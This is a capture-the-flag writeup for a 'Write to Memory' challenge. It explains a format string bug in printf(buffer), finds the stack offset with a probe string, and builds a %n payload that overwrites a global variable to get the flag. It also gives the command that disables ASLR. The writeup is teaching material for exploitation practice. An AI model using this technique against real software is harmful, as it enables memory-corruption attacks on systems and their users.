# Challenge `Write to Memory` writeup

- **Vulnerability**: What type of vulnerability is being exploited
  - Format String Injection: Uncontrolled user input.

- **Where**: Where is the vulnerability present
  - The `vuln` function, *Specifically, the line: `printf(buffer);*`

- **Impact**: What results of exploiting this vulnerability
  - Arbitrary Memory Write (and Read). Allows an attacker to overwrite global variables (like `target`) to modify program flow and retrieve the flag.

- **NOTE**: Any other observation
  - This is only possible because the binary was compiled with ASLR disabled (`echo 0 | sudo tee /proc/sys/kernel/randomize_va_space`), but the binary itself is not PIE (Position Independent Executable), meaning global variable addresses are static.

## Steps to reproduce

1. **Analyze the Source Code**:
  The source code provided in `03_write.c` shows a clear format string vulnerability:

  ```c
  void vuln() {
      char buffer[BUFFER_LEN] = {0};
      read(0, buffer, BUFFER_LEN-1);
      printf(buffer); // VULNERABILITY: User input passed directly to printf

      if (target != 0) {
          // Win condition
      }
  }

  ```

  The goal is to change the global variable `target` (initially 0) to any non-zero value.

2. **Locate the Target Address**:
  Since the binary is not PIE and ASLR is disabled for the system, we can find the static address of the `target` variable using `gdb`.
  Running `gdb ./03_write` and executing `p &target` revealed the address: `0x804c040`.

3. **Determine the Stack Offset**:
  To write to this address, we first need to know where our input buffer is located relative to the stack arguments of `printf`. We sent a probe string:
  ```text
  AAAA.%08x.%08x.%08x.%08x.%08x.%08x.%08x.%08x
  ```
  The output was:
  ```text
  AAAA.ff86433c.0000007f.08049343.00000000.f63d4e2e.f7facc28.41414141.3830252e
  ```
  The value `41414141` (hex for "AAAA") appeared as the **7th** output. This confirms our buffer starts at the 7th argument offset.
  
4. **Construct the Exploit Payload**:
  We need to use the `%n` format specifier, which writes the *number of characters printed so far* to the address pointed to by the argument.
  * **Address to write to**: `0x804c040` (the `target` variable).
  * **Value to write**: The length of the address itself (4 bytes) is sufficient to make `target != 0`.
  * **Format String**: `%7$n` (write to the address at the 7th argument).
  
  The payload structure is: `[Address of Target] + %7$n`
  ```c
  p32(target_addr) + b'%7$n'
  ```
  The raw bytes (Little Endian) of the payload: `\x40\xc0\x04\x08%7$n`
  
5. **Attack**:
  Now we just need to connect to the server and send the payload, which hopefully it should rewrite the the value of `target`, allowing us to have access to the flag.

[(POC)](write_to_memory.py)